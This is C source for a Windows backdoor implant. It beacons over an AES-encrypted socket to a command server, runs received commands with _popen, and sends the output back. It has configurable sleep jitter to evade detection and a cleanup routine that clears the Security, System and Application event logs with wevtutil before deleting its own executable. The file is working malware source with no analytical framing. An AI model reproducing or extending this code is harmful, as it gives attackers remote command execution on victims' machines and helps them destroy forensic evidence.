#include "crypto.h"
#include <winsock2.h>
#include <windows.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>




int sleep_ms = 3000; 
char key[16] = "SecretKey12345";

void encrypted_send(SOCKET sock, char* data, int data_len, char* key) {
    char iv[16];
    BCryptGenRandom(NULL, iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    char encrypted[4096];
    int enc_len = sizeof(encrypted);
    aes_encrypt(data, data_len, key, iv, encrypted, &enc_len);
    int total = 16 + enc_len;
    send(sock, (char*)&total, 4, 0);
    send(sock, iv, 16, 0);
    send(sock, encrypted, enc_len, 0);
}

int encrypted_recv(SOCKET sock, char* out, int out_size, char* key) {
    int total;
    recv(sock, (char*)&total, 4, 0);
    char iv[16];
    recv(sock, iv, 16, 0);
    int enc_len = total - 16;
    char encrypted[4096];
    recv(sock, encrypted, enc_len, 0);
    int dec_len = out_size;
    aes_decrypt(encrypted, enc_len, key, iv, out, &dec_len);
    out[dec_len] = '\0';
    return dec_len;
}



void ExecuteCommand(char *cmd, char *output, int output_size) {
    FILE *pipe = _popen(cmd, "r");
    if(pipe == NULL) return;

    output[0] = '\0';
    char line[256];
    while(fgets(line, sizeof(line), pipe) != NULL) {
        strncat(output, line, output_size - strlen(output) - 1);
    }
    _pclose(pipe);
}

void cleanup() {
	char wev_cmd[] = "cmd.exe /C wevtutil cl Security & wevtutil cl System & wevtutil cl Application";
	STARTUPINFOA si2 = { 0 };
	PROCESS_INFORMATION pi2 = { 0 };
	si2.cb = sizeof(si2);
	CreateProcessA(NULL, wev_cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si2, &pi2);
	WaitForSingleObject(pi2.hProcess, 5000);
	CloseHandle(pi2.hThread);
	CloseHandle(pi2.hProcess);


	char file_path[MAX_PATH] = { 0 };
	GetModuleFileNameA(NULL, file_path, sizeof(file_path));
	char cmd[MAX_PATH + 64];
	snprintf(cmd, sizeof(cmd), "cmd.exe /C ping 127.0.0.1 -n 2 > nul & del \"%s\"", file_path);



	STARTUPINFOA si = { 0 };
	PROCESS_INFORMATION pi = { 0 };
	si.cb = sizeof(si);
	CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
	CloseHandle(pi.hThread);
	CloseHandle(pi.hProcess);
	ExitProcess(0);
}



int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    (void)hInstance; (void)hPrevInstance; (void)lpCmdLine; (void)nCmdShow;



    WSADATA wsaData;
    SOCKET sock;
    struct sockaddr_in serv_addr;

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return 1;

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) { WSACleanup(); return 1; }

    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port   = htons(6666);
    inet_pton(AF_INET, "127.0.0.1", &serv_addr.sin_addr);

    if (connect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) == SOCKET_ERROR) {
        closesocket(sock); WSACleanup(); return 1;
    }

    
    

    while (1) {

        encrypted_send(sock, "POLL", 4, key);


        char response[4096];
        int received = encrypted_recv(sock, response, sizeof(response), key);
        if (received <= 0) break;
        response[received] = '\0';
        // Debug 
        // printf("Received: %s\n", response);
        

        if (strcmp(response, "NOP") != 0) {
            if(strcmp(response, "cleanup") == 0) {
                encrypted_send(sock, "EXIT", 4, key);
                cleanup();
            }

            
            
            if(strncmp(response, "jitter", 6) == 0) {
                char *context = NULL;
                strtok_s(response, " ", &context);
                int len = 14;
                char *basis_str = strtok_s(NULL, " ", &context);
                char *jitter_str = strtok_s(NULL, " ", &context);
                int basis_sleep = atoi(basis_str);
                int jitter_len = atoi(jitter_str);
                int variation = (rand() % (2 * jitter_len + 1)) - jitter_len;
                sleep_ms = basis_sleep * 1000 + (basis_sleep * 1000 * variation / 100);
                encrypted_send(sock, "jitter changed", 14, key);
            }

            else if(strcmp(response, "alive") == 0) {
                encrypted_send(sock, "pong", 4, key);
            }


            else {
                char result[4096] = {0};
            
                ExecuteCommand(response, result, sizeof(result));
                int len = strlen(result);
                if (len == 0) {
                    encrypted_send(sock, "no output", 9, key);
                } 

                else {
                    encrypted_send(sock, result, len, key);
                }
            }
               


        }

        Sleep(sleep_ms); 
    }

    closesocket(sock);
    WSACleanup();
    return 0;   


}
